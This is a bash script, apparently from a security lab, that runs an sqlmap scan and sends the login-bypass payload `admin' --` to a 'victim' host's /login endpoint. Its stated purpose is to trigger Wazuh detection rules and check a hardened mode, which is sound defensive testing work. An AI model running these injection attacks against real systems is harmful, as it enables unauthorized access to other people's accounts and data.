#!/usr/bin/env bash
# Scenario 3: SQL injection against /login.
# Default: an sqlmap scan of the GET login endpoint. This leaves a burst of
# requests with sqlmap's User-Agent in the nginx access log (Wazuh 100130/100131).
# --verify-bypass: send the classic `admin' --` payload with curl and print
# BYPASS_OK if the login is bypassed (302) — used by the hardened-mode test.
# Lab network only. MITRE T1190.
set -uo pipefail

if [[ "${1:-}" == "--verify-bypass" ]]; then
  code=$(curl -s -o /dev/null -w '%{http_code}' \
    --get --data-urlencode "username=admin' --" --data-urlencode "password=x" \
    "http://victim/login")
  if [[ "$code" == "302" ]]; then echo "BYPASS_OK"; else echo "BYPASS_BLOCKED ($code)"; fi
  exit 0
fi

sqlmap -u "http://victim/login?username=a&password=b" --batch --level 2 --ignore-code 401 --flush-session \
  2>&1 | tail -5 || true
